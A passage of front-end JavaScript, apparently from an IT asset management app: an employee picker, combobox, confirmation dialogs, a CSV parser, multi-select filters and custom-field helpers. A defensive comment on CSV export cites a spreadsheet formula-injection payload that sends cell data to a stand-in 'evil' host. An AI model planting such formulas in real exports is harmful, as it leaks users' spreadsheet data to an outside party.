    results.innerHTML = list.map((p) => `
      <button type="button" class="emp-search-item" data-id="${esc(p.id)}"
        data-name="${esc(p.fullName)}" data-dept="${esc(p.department || '')}" data-email="${esc(p.email || '')}">
        <span class="avatar">${esc(initials(p.fullName))}</span>
        <div class="grow">
          <strong>${esc(p.fullName)}</strong>
          <span class="cell-sub">${esc(p.department || '—')} · ${esc(p.email || '')}</span>
        </div>
      </button>`).join('');
    results.querySelectorAll('.emp-search-item').forEach((btn) => {
      btn.addEventListener('click', () => {
        showPicked({
          id: btn.dataset.id,
          fullName: btn.dataset.name,
          department: btn.dataset.dept,
          email: btn.dataset.email,
        });
      });
    });
  }

  async function runSearch(term, my) {
    try {
      const qParam = term
        ? `&search=${encodeURIComponent(term)}`
        : '';
      const base = typeof searchUrl==='function' ? searchUrl() : searchUrl || '/employees?status=Active';
      const sep = base.includes('?') ? '&' : '?';
      const res = await api(`${base}${sep}limit=40${qParam}`);
      if (my !== seq) return;
      renderList(employeeList(res).items);
    } catch {
      if (my === seq) renderList([]);
    }
  }

  $('[data-clear]', container).addEventListener('click', () => showPicked(null));

  q.addEventListener('focus', () => {
    clearTimeout(timer);
    setError('');
    const term = q.value.trim();
    // Empty focus → browse recent/active people so this never looks like a blank select.
    if (term.length < 1) {
      const my = ++seq;
      results.innerHTML = `<div class="cell-sub">${esc(t('common.loading') || 'Loading…')}</div>`;
      runSearch('', my);
    }
  });

  q.addEventListener('input', () => {
    clearTimeout(timer);
    setError('');
    const term = q.value.trim();
    const my = ++seq;
    if (term.length < 1) {
      timer = setTimeout(() => runSearch('', my), 120);
      return;
    }
    results.innerHTML = `<div class="cell-sub">${esc(t('common.loading') || 'Loading…')}</div>`;
    timer = setTimeout(() => runSearch(term, my), 200);
  });

  if (current && current.id && !current.department) {
    api(`/employees?status=Active&limit=5&search=${encodeURIComponent(current.fullName || '')}`)
      .then((res) => {
        const hit = employeeList(res).items.find((p) => p.id === current.id);
        if (hit) showPicked(hit);
      })
      .catch(() => {});
  }

  return {
    getId: () => hidden.value || null,
    getSelected: () => (current ? { ...current } : null),
    setSelected: showPicked,
    clear: () => showPicked(null),
    validate() {
      if (!required) { setError(''); return true; }
      if (hidden.value) { setError(''); return true; }
      setError(t('network.ownerRequired') || 'Responsible person is required');
      find.classList.remove('hidden');
      q.focus();
      return false;
    },
  };
}

/**
 * Lightweight searchable combobox over an in-memory list — a styled replacement
 * for a native <datalist> (which renders an un-styleable dropdown and only
 * resolves on an exact match). Filters client-side by label + sub text, supports
 * keyboard nav, clear, and a preselected value. Returns { getSelected, getId,
 * setSelected, clear }. onSelect(item|null) fires on every pick.
 */
function mountCombobox(container, {
  maxResults = 60,
  items = [], labelOf = (x) => String(x), subOf = () => '', idOf = (x) => x.id,
  value = null, placeholder = '', emptyText = null, onSelect = null, disabled = false,
} = {}) {
  let current = value || null;
  const ph = placeholder || (t('common.search') || 'Search…');
  container.classList.add('combo');
  container.innerHTML = `
    <div class="combo-box">
      <span class="ms ms-sm combo-ic">search</span>
      <input type="text" class="combo-input" autocomplete="off" spellcheck="false" placeholder="${esc(ph)}" ${disabled ? 'disabled' : ''} value="${current ? esc(labelOf(current)) : ''}">
      <button type="button" class="combo-clear" tabindex="-1" title="${esc(t('common.remove') || 'Clear')}"><span class="ms ms-sm">close</span></button>
    </div>
    <div class="combo-menu" hidden></div>`;
  const input = container.querySelector('.combo-input');
  const menu = container.querySelector('.combo-menu');
  const clearBtn = container.querySelector('.combo-clear');
  const setHasValue = () => container.classList.toggle('has-value', !!current);
  setHasValue();

  let activeIdx = -1;
  let filtered = [];
  const pick = (it) => {
    current = it || null;
    input.value = it ? labelOf(it) : '';
    setHasValue();
    menu.hidden = true;
    if (typeof onSelect === 'function') onSelect(current);
  };
  const renderMenu = () => {
    const q = input.value.trim().toLowerCase();
    filtered = items.filter((it) => !q || (labelOf(it) + ' ' + subOf(it)).toLowerCase().includes(q)).slice(0, maxResults);
    activeIdx = -1;
    if (!filtered.length) {
      menu.innerHTML = `<div class="combo-empty">${esc(emptyText || t('common.noResults') || 'No results')}</div>`;
      return;
    }
    menu.innerHTML = filtered.map((it, i) => {
      const sub = subOf(it);
      return `<button type="button" class="combo-item" data-i="${i}">
        <span class="combo-item-main">${esc(labelOf(it))}</span>${sub ? `<span class="combo-item-sub">${esc(sub)}</span>` : ''}</button>`;
    }).join('');
    menu.querySelectorAll('.combo-item').forEach((btn) => {
      // mousedown (not click) so it fires before the input's blur closes the menu.
      btn.addEventListener('mousedown', (e) => { e.preventDefault(); pick(filtered[Number(btn.dataset.i)]); });
    });
  };
  const openMenu = () => { if (disabled) return; renderMenu(); menu.hidden = false; };

  input.addEventListener('focus', openMenu);
  input.addEventListener('input', openMenu);
  input.addEventListener('keydown', (e) => {
    if (menu.hidden) return;
    const opts = menu.querySelectorAll('.combo-item');
    if (e.key === 'ArrowDown') { e.preventDefault(); activeIdx = Math.min(activeIdx + 1, opts.length - 1); }
    else if (e.key === 'ArrowUp') { e.preventDefault(); activeIdx = Math.max(activeIdx - 1, 0); }
    else if (e.key === 'Enter') { if (activeIdx >= 0 && filtered[activeIdx]) { e.preventDefault(); pick(filtered[activeIdx]); } return; }
    else if (e.key === 'Escape') { menu.hidden = true; return; }
    else return;
    opts.forEach((b, i) => b.classList.toggle('active', i === activeIdx));
    if (opts[activeIdx]) opts[activeIdx].scrollIntoView({ block: 'nearest' });
  });
  input.addEventListener('blur', () => { setTimeout(() => { menu.hidden = true; input.value = current ? labelOf(current) : ''; }, 120); });
  clearBtn.addEventListener('click', () => { pick(null); input.focus(); });

  return { getSelected: () => current, getId: () => (current ? idOf(current) : null), setSelected: pick, clear: () => pick(null) };
}

/**
 * Every question the app asks before doing something. id: [kind, icon, busy word,
 * bullets, undo line, extra]. Kinds: plain (nothing is lost), caution (can be put
 * right, but somebody feels it now), final (no way back). Bullets are a count of
 * cf.<id>.1..n or a list of keys; the undo line is cf.<id>.u unless named.
 * `extra`: ok (another button text), purple (a final approval: red would read as
 * "reject"), undoIcon, retry (a 409 here only means "busy", so it may be retried).
 */
const CONFIRMS = {
  noticeDel: ['final', 'delete', 'del', ['notif.removeHint'], 'cf.u.no', { ok: 'common.delete' }],
  noticesClear: ['final', 'delete', 'del', ['notif.removeHint'], 'cf.u.no', { ok: 'notif.clearRead' }],
  backup: ['plain', 'cloud_upload', 'start', 2, '', { retry: true }],
  backupSave: ['caution', 'settings_backup_restore', 'save', 3],
  block: ['caution', 'person_off', 'do', 3, 'cf.u.any'],
  userDel: ['final', 'delete_forever', 'del', 3, 'cf.u.no'],
  sso: ['caution', 'link_off', 'do', 1],
  roleMe: ['caution', 'manage_accounts', 'save', 1],
  ownerOff: ['caution', 'manage_accounts', 'save', 1],
  group: ['final', 'group_off', 'del', 1, 'cf.u.no'],
  mfa: ['caution', 'phonelink_lock', '', 1, null],
  lock: ['caution', 'lock_clock', 'do', 1],
  end: ['caution', 'logout', 'end', 1, 'cf.u.login'],
  endAll: ['caution', 'logout', 'end', 1, 'cf.u.login'],
  endMine: ['caution', 'logout', 'end', ['cf.end.1'], '', { ok: 'cf.end.ok' }],
  sell: ['final', 'sell', 'do', 2, 'cf.u.no', { purple: true }],
  report: ['caution', 'event_busy', 'del', 1, 'cf.u.again'],
  reclaimSeat: ['caution', 'assignment_return', 'do', 1, null],
  verifStop: ['caution', 'event_busy', 'do', 2],
  rules: ['caution', 'rule', 'start', 1],
  retryJob: ['caution', 'replay', 'start', 2, '', { ok: 'cf.retry' }],
  pastStart: ['plain', 'event', 'save', 1],
  zimDrop: ['caution', 'scan_delete', 'del', 1],
  zimSave: ['final', 'rule', 'save', 2, 'cf.u.no', { purple: true }],
  change: ['caution', 'published_with_changes', 'appr', 1],
  team: ['caution', 'group_remove', 'del', 1, 'cf.u.again'],
  acting: ['caution', 'badge', 'save', 1],
  purchase: ['final', 'shopping_cart', 'appr', 1, 'cf.u.appr', { purple: true }],
  scrap: ['final', 'recycling', 'appr', 1, 'cf.u.appr', { purple: true }],
  sale: ['final', 'sell', 'appr', 1, 'cf.u.appr', { purple: true }],
  loan: ['caution', 'event_repeat', 'appr', 0],
  request: ['final', 'fact_check', 'appr', 1, 'cf.u.appr', { purple: true }],
  reject: ['caution', 'block', 'rej', 1, '', { undoIcon: 'info' }],
  denyLoan: ['caution', 'event_busy', 'rej', 1, '', { undoIcon: 'info' }],
  withdraw: ['caution', 'undo', 'do', 2],
  grant: ['caution', 'person_add', 'do', 2],
  stopAccess: ['caution', 'person_off', 'do', 2, 'cf.u.any'],
  doc: ['final', 'delete_forever', 'del', 2],
  lineBack: ['caution', 'sim_card', 'do', 1],
  lineCancel: ['caution', 'sim_card', 'do', 2],
  count: ['final', 'inventory', 'end', 2, 'cf.u.no'],
  article: ['final', 'delete_forever', 'del', 1, 'cf.u.no'],
  ai: ['caution', 'auto_awesome', 'del', 2],
  mail: ['caution', 'mail', 'del', 2, '', { ok: 'cf.ai.ok' }],
  apiKey: ['final', 'key_off', 'do', 1],
  field: ['final', 'delete_forever', 'del', 1, 'cf.u.no'],
  location: ['caution', 'location_off', 'del', 1],
  proofOn: ['plain', 'verified_user', 'save', 1],
  proofOff: ['caution', 'remove_moderator', 'save', 2],
  takeBack: ['caution', 'assignment_return', 'do', 1],
  extend: ['plain', 'event_repeat', 'do', 1, '', { undoIcon: 'info' }],
  book: ['plain', 'event_available', 'do', 1],
  release: ['caution', 'event_busy', 'do', 1],
  wipeCancel: ['caution', 'cancel', 'do', 1],
  wipeReject: ['caution', 'block', 'rej', ['cf.wipeCancel.1'], 'cf.wipeCancel.u'],
  wipeVerify: ['final', 'verified_user', 'do', 1, '', { purple: true }],
  wipeUpload: ['final', 'upload_file', 'do', 1, '', { purple: true }],
  budget: ['plain', 'savings', 'save', 1, 'cf.u.change'],
  shareOn: ['plain', 'person_add', 'save', 1],
  shareOff: ['caution', 'person_remove', 'do', 1],
  rule: ['caution', 'rule', 'del', 2],
  mfaOn: ['caution', 'phonelink_lock', 'save', 1, 'cf.u.change'],
  mfaOff: ['caution', 'phonelink_lock', 'save', 0, 'cf.u.change', { ok: 'cf.proofOff.ok' }],
  msLink: ['caution', 'link', 'do', 2],
  msUnlink: ['caution', 'link_off', 'do', 2],
  msSkip: ['caution', 'person_off', 'do', ['cf.msUnlink.2', 'cf.msSkip.2'], 'cf.msUnlink.u'],
  msRestore: ['caution', 'person_add', 'do', 1],
  msSync: ['caution', 'sync', 'start', 2],
  sameName: ['plain', 'content_copy', 'save', 1],
  supplier: ['final', 'delete_forever', 'del', 3, 'cf.u.no'],
  contract: ['final', 'delete_forever', 'del', 2, 'cf.u.no'],
  stockCard: ['final', 'delete_forever', 'del', 2, 'cf.u.no'],
  company: ['final', 'delete_forever', 'del', 2, 'cf.u.no'],
  dept: ['caution', 'domain_disabled', 'del', 3],
  keep: ['plain', 'devices', 'do', 2, '', { undoIcon: 'info' }],
  looked: ['caution', 'done_all', 'do', 1, '', { ok: 'vf.looked', undoIcon: 'info' }],
};
const UNDO_ICONS = { plain: 'check_circle', caution: 'undo', final: 'lock' };

/**
 * The one confirmation window. `run(value)` does the work while the window
 * waits: it stays open with the reason when the work fails, and a second click
 * sends nothing. Resolves to what `run` returned (or true) once the window is
 * gone, and to false when it was called off.
 *
 * `name`/`sub` (text or list) name the record, `rows` lists facts ([label, text]), `vars` fills
 * {x} in the texts, `show` picks bullets (1-based), `undo` swaps the last line. `reason: { max }` asks why,
 * `select: { label, options }` offers a choice; both reach `run`. `receipt` keeps
 * the button off until the box is ticked. `refresh` runs once a window that turned
 * out to show something outdated is closed. `leave: { label, run }` adds a way out
 * once the work has failed. Without `run` it only informs.
 */
function confirmAction(id, {
  name, sub, icon, rows = [], vars = {}, show, undo, reason, select, review, receipt = false,
  errorText = approvalErrorText, refresh, leave, run,
} = {}) {
  const [kind, defaultIcon, busyWord, bullets, defaultUndo, extra = {}] = CONFIRMS[id];
  const undoKey = defaultUndo === null ? null : undo || defaultUndo || `cf.${id}.u`;
  const about = Array.isArray(sub) ? sub.filter(Boolean).join(' · ') : sub;
  const say = (key) => Object.entries(vars).reduce((text, [k, v]) => text.replaceAll(`{${k}}`, v ?? '—'), t(key));
  const mark = (glyph) => `<span class="ms" aria-hidden="true">${esc(glyph)}</span>`;
  const lines = (Array.isArray(bullets) ? bullets : Array.from({ length: bullets }, (_, i) => `cf.${id}.${i + 1}`))
    .filter((_, i) => !show || show.includes(i + 1));
  const facts = rows.filter(([, value]) => value != null && value !== '');
  const okText = say(extra.ok || `cf.${id}.ok`);
  return new Promise((resolve) => {
    let working = false;
    let stale = false;
    let closed = false;
    let finished = false;
    openModal({
      stack: true,
      title: say(`cf.${id}.t`),
      onClose() {
        closed = true;
        if (working || finished) return;
        resolve(false);
        // This runs just before the window is taken away; `refresh` may close the one below.
        if (stale && refresh) Promise.resolve().then(refresh);
      },
      body: `<div class="cfm" data-kind="${kind}">
        ${name ? `<div class="cfm-record">${mark(icon || defaultIcon)}<div><strong>${esc(name)}</strong>${about ? `<small>${esc(about)}</small>` : ''}</div></div>` : ''}
        ${facts.length ? `<dl>${facts.map(([label, value]) => `<div><dt>${esc(label)}</dt><dd>${esc(value)}</dd></div>`).join('')}</dl>` : ''}
        ${lines.length ? `<ul class="cfm-lines">${lines.map((key) => `<li>${esc(say(key))}</li>`).join('')}</ul>` : ''}
        ${review?.html || ''}
        ${select ? `<label><span>${esc(select.label)}</span><select data-cfm-value>${select.options.map((o) => `<option value="${esc(o.value)}">${esc(o.label)}</option>`).join('')}</select></label>` : ''}
        ${reason ? `<label><span>${esc(t('cf.reject.label'))}</span><textarea data-cfm-value rows="4" maxlength="${reason.max}" aria-required="true"></textarea><small>${esc(t('cf.reject.help'))}</small></label>` : ''}
        ${receipt ? `<label class="cfm-check"><input type="checkbox" data-cfm-receipt><span>${esc(t('lc.confirm'))}</span></label>` : ''}
        ${undoKey === null ? '' : `<div class="cfm-undo">${mark(extra.undoIcon || UNDO_ICONS[kind])}<span>${esc(say(undoKey))}</span></div>`}
        <div class="cfm-error" role="alert" hidden></div>
        ${leave ? `<button type="button" class="btn btn-outline" data-cfm-leave hidden>${esc(leave.label)}</button>` : ''}
      </div>`,
      foot: run ? `<button type="button" class="btn btn-outline" data-close>${esc(t('cf.back'))}</button>
        <button type="button" class="btn ${kind === 'final' && !extra.purple ? 'btn-danger' : 'btn-primary'}" data-cfm-ok${receipt ? ' disabled' : ''}>${esc(okText)}</button>`
        : `<button type="button" class="btn btn-primary" data-close>${esc(t('common.close'))}</button>`,
      onMount(overlay) {
        const back = $('.modal-foot [data-close]', overlay);
        if (!run) { back.focus(); return; }
        const ok = $('[data-cfm-ok]', overlay);
        if (review) review.mount(overlay, ok);
        const field = reason || select ? $('[data-cfm-value]', overlay) : null;
        const box = $('.cfm-error', overlay);
        const out = leave ? $('[data-cfm-leave]', overlay) : null;
        if (out) out.addEventListener('click', () => { closeModal(false, overlay); leave.run(); });
        if (reason) field.addEventListener('input', () => field.removeAttribute('aria-invalid'));
        const tick = receipt ? $('[data-cfm-receipt]', overlay) : null;
        if (tick) tick.addEventListener('change', () => { ok.disabled = !tick.checked; });
        ((reason && field) || tick || (kind === 'final' ? back : ok)).focus();
        ok.addEventListener('click', async () => {
          if (working || finished) return;
          const value = field ? field.value.trim() : undefined;
          if (reason && !value) {
            field.setAttribute('aria-invalid', 'true');
            field.focus();
            return;
          }
          const locked = [ok, back, out, field, tick].filter(Boolean);
          working = true;
          box.hidden = true;
          locked.forEach((el) => { el.disabled = true; });
          ok.innerHTML = `<span class="btn-spin" aria-hidden="true"></span>${esc(t('cf.w.' + busyWord))}`;
          // A disabled button drops the focus out of the window; the cross still works.
          $('.modal-head [data-close]', overlay)?.focus();
          try {
            const result = await run(value, review?.value());
            finished = true;
            closeModal(false, overlay);
            resolve(result ?? true);
          } catch (err) {
            working = false;
            stale = err.status === 404 || (approvalMoved(err) && !extra.retry);
            const text = errorText(err);
            if (closed) {
              toast(text, 'error');
              resolve(false);
              if (stale && refresh) refresh();
              return;
            }
            locked.forEach((el) => { el.disabled = false; });
            box.innerHTML = `${mark('error')}<span>${esc(text)}</span>`;
            box.hidden = false;
            box.scrollIntoView?.({ block: 'nearest' });
            if (out) out.hidden = stale;
            if (stale) {
              ok.remove();
              if (field) field.disabled = true;
              back.textContent = t('common.close');
              back.focus();
            } else {
              ok.textContent = t('cf.retry');
              ok.focus();
            }
          }
        });
      },
    });
  });
}

/** Why a direct fetch() was refused, in the reader's language; api() does this by itself. */
async function refusalText(resp) {
  const body = await resp.json().catch(() => ({}));
  return serverText(body.error, body.details) || `${t('common.error')} (${resp.status})`;
}

/** Why sign-in details were not mailed: a sentence first, then the mail server's own words. */
function mailNotSentText(result) {
  if (result.emailStatus !== 'failed') return t('emp.grantSmtpOff');
  return t('emp.grantEmailFailed') + (result.emailError ? ` (${result.emailError})` : '');
}

/**
 * In-app replacement for window.prompt: a stacked modal with a single field.
 * `onSubmit(value)` runs on OK — it owns closing the modal(s) on success (call
 * closeModal()/closeModal(true) inside it). If it throws, the modal stays open,
 * the button re-enables, and the error is toasted. Cancel/backdrop/Esc dismiss.
 * Opens with `stack:true`, so it can sit on top of another modal.
 */
function promptModal({ title, label, placeholder = '', value = '', multiline = false, okText, okDanger = false, required = false }, onSubmit) {
  const field = multiline
    ? `<textarea id="prompt-input" class="prompt-input" rows="3" placeholder="${esc(placeholder)}">${esc(value)}</textarea>`
    : `<input id="prompt-input" type="text" class="prompt-input" placeholder="${esc(placeholder)}" value="${esc(value)}">`;
  openModal({
    title: title || t('common.confirm'),
    stack: true,
    body: `${label ? `<label class="prompt-label" for="prompt-input">${esc(label)}</label>` : ''}${field}`,
    foot: `<button class="btn btn-outline" data-close>${esc(t('common.cancel'))}</button>
           <button class="btn ${okDanger ? 'btn-danger' : 'btn-primary'}" id="prompt-ok">${esc(okText || t('common.ok') || 'OK')}</button>`,
    onMount(overlay) {
      const input = $('#prompt-input', overlay);
      const okBtn = $('#prompt-ok', overlay);
      if (input) setTimeout(() => input.focus(), 30);
      const submit = async () => {
        const val = input ? input.value : '';
        if (required && !val.trim()) { if (input) input.focus(); return; }
        const okLabel = okBtn.innerHTML;
        okBtn.disabled = true;
        okBtn.innerHTML = '<span class="btn-spin"></span>' + okLabel;
        try { await onSubmit(val); }
        catch (err) { okBtn.disabled = false; okBtn.innerHTML = okLabel; toast(err.message, 'error'); }
      };
      okBtn.addEventListener('click', submit);
      if (input && !multiline) {
        input.addEventListener('keydown', (e) => { if (e.key === 'Enter') { e.preventDefault(); submit(); } });
      }
    },
  });
}

/*
 * Minimal CSV parser for the import flows. Handles quoted fields (with "" as
 * an escaped quote), CRLF, and auto-detects ; vs , as the separator (Turkish
 * Excel saves CSV with semicolons). Returns an array of objects keyed by the
 * header row.
 */
function parseCsv(text) {
  const src = String(text || '').replace(/^﻿/, '');
  const firstLine = src.slice(0, src.indexOf('\n') === -1 ? src.length : src.indexOf('\n'));
  const sep = (firstLine.match(/;/g) || []).length >= (firstLine.match(/,/g) || []).length ? ';' : ',';

  const rows = [];
  let field = '', row = [], inQ = false;
  for (let i = 0; i < src.length; i++) {
    const ch = src[i];
    if (inQ) {
      if (ch === '"') {
        if (src[i + 1] === '"') { field += '"'; i++; } else inQ = false;
      } else field += ch;
    } else if (ch === '"') inQ = true;
    else if (ch === sep) { row.push(field); field = ''; }
    else if (ch === '\n' || ch === '\r') {
      if (ch === '\r' && src[i + 1] === '\n') i++;
      row.push(field); field = '';
      if (row.some((c) => c.trim() !== '')) rows.push(row);
      row = [];
    } else field += ch;
  }
  row.push(field);
  if (row.some((c) => c.trim() !== '')) rows.push(row);

  if (rows.length < 2) return [];
  const head = rows[0].map((h) => h.trim());
  return rows.slice(1).map((r) => Object.fromEntries(head.map((h, i) => [h, (r[i] ?? '').trim()])));
}

/* ---------- Multi-select toolbar filters (Network / Hardware / Employees) ---------- */
function csvList(v) {
  return String(v || '').split(',').map((s) => s.trim()).filter(Boolean);
}

/**
 * Neutralize spreadsheet formula injection in an exported CSV cell value.
 * A leading = + - @ (or tab/CR) makes Excel/Sheets treat the cell as a formula,
 * so a field like `=HYPERLINK("http://evil"&A1)` would execute on open. Prefix a
 * single quote to force text — but leave plain numbers (incl. negatives / phone
 * `+90…`) untouched so report figures aren't corrupted. Caller still wraps the
 * result in quotes and doubles any embedded quotes.
 */
function csvCell(v) {
  const s = String(v == null ? '' : v);
  if (/^[=+\-@\t\r]/.test(s) && !/^[+-]?\d+(\.\d+)?$/.test(s)) return `'${s}`;
  return s;
}

function multiSelectHtml({ id, allLabel, selected, options }) {
  const selList = Array.isArray(selected) ? selected : csvList(selected);
  const n = selList.length;
  const label = n === 0
    ? allLabel
    : (n === 1
      ? (options.find((o) => o.value === selList[0])?.label || selList[0])
      : `${allLabel}`);
  const sel = new Set(selList);
  return `
    <div class="msel" data-msel="${esc(id)}">
      <button type="button" class="msel-btn" aria-haspopup="listbox" aria-expanded="false">
        <span class="msel-label">${esc(label)}</span>
        ${n > 1 ? `<span class="msel-count">${n}</span>` : (n === 1 ? `<span class="msel-count">1</span>` : '')}
        <span class="ms">expand_more</span>
      </button>
      <div class="msel-menu" role="listbox">
        ${options.length === 0
          ? `<div class="msel-empty">${esc(t('common.noOptions'))}</div>`
          : options.map((o) => `
            <label>
              <input type="checkbox" value="${esc(o.value)}" ${sel.has(o.value) ? 'checked' : ''}>
              <span>${esc(o.label)}</span>
            </label>`).join('')}
      </div>
    </div>`;
}

/**
 * Debounced list search that survives full-view re-renders (hash navigation).
 * Remember caret before navigate; restore focus after the new input is mounted.
 */
function bindDebouncedSearch(input, { getValue, apply, delay = 400, inPlace = false } = {}) {
  if (!input) return;
  const foc = window.__itacmSearchFocus;
  const live = window.__itacmSearchLive;
  if (!inPlace && foc && foc.id === input.id) {
    window.__itacmSearchFocus = null;
    // The re-render rebuilt this input from the committed search value. If the
    // user kept typing while the results were being fetched, those keystrokes
    // live only in __itacmSearchLive — restore them so nothing is lost (this is
    // why "1337" used to drop the last char: the input was replaced mid-typing).
    let caret = foc.pos;
    if (live && live.id === input.id && String(live.value) !== String(input.value || '')) {
      input.value = live.value;
      caret = live.pos;
    }
    window.__itacmSearchLive = null;
    requestAnimationFrame(() => {
      input.focus();
      const pos = Math.min(Number(caret) || 0, input.value.length);
      try { input.setSelectionRange(pos, pos); } catch { /* ignore */ }
    });
    // If the restored value is newer than what was actually applied, catch the
    // results up to it (converges: after this apply, live === committed).
    const liveTrim = String(input.value || '').trim();
    const committed = String(typeof getValue === 'function' ? (getValue() || '') : '').trim();
    if (liveTrim !== committed && typeof apply === 'function') {
      setTimeout(() => {
        if (input.isConnected && String(input.value || '').trim() === liveTrim) apply(liveTrim);
      }, delay);
    }
  }
  let timer;
  input.addEventListener('input', () => {
    // Mirror the live value on every keystroke so a re-render triggered mid-typing
    // can restore exactly what is in the box, not the older committed value.
    if (!inPlace) window.__itacmSearchLive = {
      id: input.id,
      value: input.value,
      pos: input.selectionStart ?? input.value.length,
    };
    clearTimeout(timer);
    timer = setTimeout(() => {
      if (!input.isConnected) return;
      const next = String(input.value || '').trim();
      const cur = String(typeof getValue === 'function' ? (getValue() || '') : '').trim();
      if (next === cur) return;
      if (!inPlace) window.__itacmSearchFocus = {
        id: input.id,
        pos: input.selectionStart ?? input.value.length,
      };
      apply(next);
    }, delay);
  });
}

function mountMultiSelects(root, onChangeMap) {
  if (!root) return;

  const closeAll = (apply) => {
    root.querySelectorAll('.msel.open').forEach((w) => {
      w.classList.remove('open');
      w.querySelector('.msel-btn')?.setAttribute('aria-expanded', 'false');
      if (apply && w.dataset.dirty === '1') {
        w.dataset.dirty = '0';
        const key = w.dataset.msel;
        const menu = w.querySelector('.msel-menu');
        const vals = [...menu.querySelectorAll('input[type="checkbox"]:checked')].map((c) => c.value);
        const fn = onChangeMap[key];
        if (fn) fn(vals);
      }
    });
  };

  root.querySelectorAll('.msel').forEach((wrap) => {
    const btn = wrap.querySelector('.msel-btn');
    const menu = wrap.querySelector('.msel-menu');
    if (!btn || !menu) return;

    btn.addEventListener('click', (e) => {
      e.stopPropagation();
      const willOpen = !wrap.classList.contains('open');
      closeAll(true);
      if (willOpen) {
        wrap.classList.add('open');
        btn.setAttribute('aria-expanded', 'true');
      }
    });

    menu.addEventListener('click', (e) => e.stopPropagation());

    menu.querySelectorAll('input[type="checkbox"]').forEach((cb) => {
      cb.addEventListener('change', () => {
        wrap.dataset.dirty = '1';
        const vals = [...menu.querySelectorAll('input[type="checkbox"]:checked')].map((c) => c.value);
        const countEl = btn.querySelector('.msel-count');
        const labelEl = btn.querySelector('.msel-label');
        if (vals.length === 0) {
          if (countEl) countEl.remove();
        } else if (countEl) {
          countEl.textContent = String(vals.length);
        } else {
          const span = document.createElement('span');
          span.className = 'msel-count';
          span.textContent = String(vals.length);
          labelEl?.after(span);
        }
      });
    });
  });

  if (!mountMultiSelects._docBound) {
    mountMultiSelects._docBound = true;
    document.addEventListener('click', () => {
      document.querySelectorAll('.msel.open').forEach((w) => {
        w.dispatchEvent(new CustomEvent('msel-close-request'));
      });
    });
  }

  root.querySelectorAll('.msel').forEach((wrap) => {
    wrap.addEventListener('msel-close-request', () => {
      if (!wrap.classList.contains('open')) return;
      wrap.classList.remove('open');
      wrap.querySelector('.msel-btn')?.setAttribute('aria-expanded', 'false');
      if (wrap.dataset.dirty === '1') {
        wrap.dataset.dirty = '0';
        const key = wrap.dataset.msel;
        const menu = wrap.querySelector('.msel-menu');
        const vals = [...menu.querySelectorAll('input[type="checkbox"]:checked')].map((c) => c.value);
        const fn = onChangeMap[key];
        if (fn) fn(vals);
      }
    });
  });
}

/** ---------- Custom fields (Integrations → used on asset / employee / contract forms) ---------- */

async function fetchCustomFields(entity, entityId) {
  if (!Auth.canIam("integration", "read")) return { defs: [], values: {} };
  const [defs, values] = await Promise.all([
    api(`/integrations/custom-fields/${entity}`).catch(() => []),
    entityId
      ? api(`/integrations/custom-fields/${entity}/${entityId}/values`).catch(() => ({}))
      : Promise.resolve({}),
  ]);
  return {
    defs: Array.isArray(defs) ? defs : [],
    values: values && typeof values === 'object' ? values : {},
  };
}

function renderCustomFieldsHtml(defs, values = {}) {
  if (!defs || !defs.length) return '';
  const fields = defs.map((d) => {
    const key = d.fieldKey;
    const val = values[key] != null ? String(values[key]) : '';
    const req = d.required ? 'required' : '';
    const opts = Array.isArray(d.options) ? d.options : [];
    let control;
    if (d.fieldType === 'select' && opts.length) {
      const known = !val || opts.map(String).includes(val);
      control = `<select name="cf__${esc(key)}" data-cf-key="${esc(key)}" ${req}>
        <option value="">—</option>
        ${known ? '' : `<option value="${esc(val)}" selected>${esc(val)}</option>`}
        ${opts.map((o) => `<option value="${esc(o)}" ${val === String(o) ? 'selected' : ''}>${esc(o)}</option>`).join('')}
      </select>`;
    } else if (d.fieldType === 'date') {
      control = `<input type="date" name="cf__${esc(key)}" data-cf-key="${esc(key)}" value="${esc(val)}" ${req}>`;
    } else if (d.fieldType === 'number') {
      control = `<input type="number" name="cf__${esc(key)}" data-cf-key="${esc(key)}" value="${esc(val)}" ${req}>`;
    } else {
      // text, or select without options yet — free text so the field is still usable
      control = `<input type="text" name="cf__${esc(key)}" data-cf-key="${esc(key)}" value="${esc(val)}" ${req}
        placeholder="${d.fieldType === 'select' && !opts.length ? esc(t('cf.noOptionsYet')) : ''}">`;
    }
    return `<div class="form-field"><label>${esc(d.label)}${d.required ? ' *' : ''}
      <span class="ob-hint mono">(${esc(key)})</span></label>${control}</div>`;
  }).join('');
  return `
    <div class="form-field full" style="margin-top:4px;padding-top:10px;border-top:1px solid var(--border,#e8e6f0)">
      <h4 style="margin:0 0 4px;font-size:13px">${esc(t('hw.d.secCustom'))}</h4>
      <p class="cell-sub" style="margin:0">${esc(t('cf.sectionHint'))}</p>
    </div>
    ${fields}`;
}

function collectCustomFieldValues(root, defs) {
  const out = {};
  if (!defs || !defs.length) return out;
  for (const d of defs) {
    const input = root.querySelector(`[data-cf-key="${CSS.escape ? CSS.escape(d.fieldKey) : d.fieldKey}"]`)
      || root.querySelector(`[name="cf__${d.fieldKey}"]`);
    out[d.fieldKey] = input ? String(input.value || '').trim() : '';
  }
  return out;
}

/** Map defs+values into formModal field descriptors (employee / contract). */
function customFieldsAsFormFields(defs, values = {}) {
  return (defs || []).map((d) => {
    const opts = Array.isArray(d.options) ? d.options : [];
    const base = {
      name: `cf__${d.fieldKey}`,
      label: `${d.label}${d.required ? ' *' : ''} (${d.fieldKey})`,
      required: !!d.required,
      value: values[d.fieldKey] != null ? values[d.fieldKey] : '',
    };
    if (d.fieldType === 'select' && opts.length) {
      return {
        ...base,
        type: 'select',
        options: [{ value: '', label: '—' }, ...opts.map((o) => ({ value: o, label: o }))],
      };
    }
    if (d.fieldType === 'date') return { ...base, type: 'date' };
    if (d.fieldType === 'number') return { ...base, type: 'number' };
    return { ...base, type: 'text' };
  });
}

function peelCustomFieldPayload(data, defs) {
  const values = {};
  const cleaned = { ...data };
  for (const d of defs || []) {
    const k = `cf__${d.fieldKey}`;
    if (k in cleaned) {
      values[d.fieldKey] = cleaned[k] != null ? String(cleaned[k]).trim() : '';
      delete cleaned[k];
    }
  }
  return { body: cleaned, values };
}

async function saveCustomFieldValues(entity, entityId, values) {
  if (!entityId || !values || typeof values !== 'object') return;
  await api(`/integrations/custom-fields/${entity}/${entityId}/values`, {
    method: 'PUT',
    body: values,
  });
}

function customFieldsDetailHtml(defs, values = {}) {
  if (!defs || !defs.length) return '';
  const rows = defs.map((d) => {
    const v = values[d.fieldKey];
    if (v == null || String(v).trim() === '') return '';
    return `<div><span class="cell-sub">${esc(d.label)}</span><div>${esc(v)}</div></div>`;
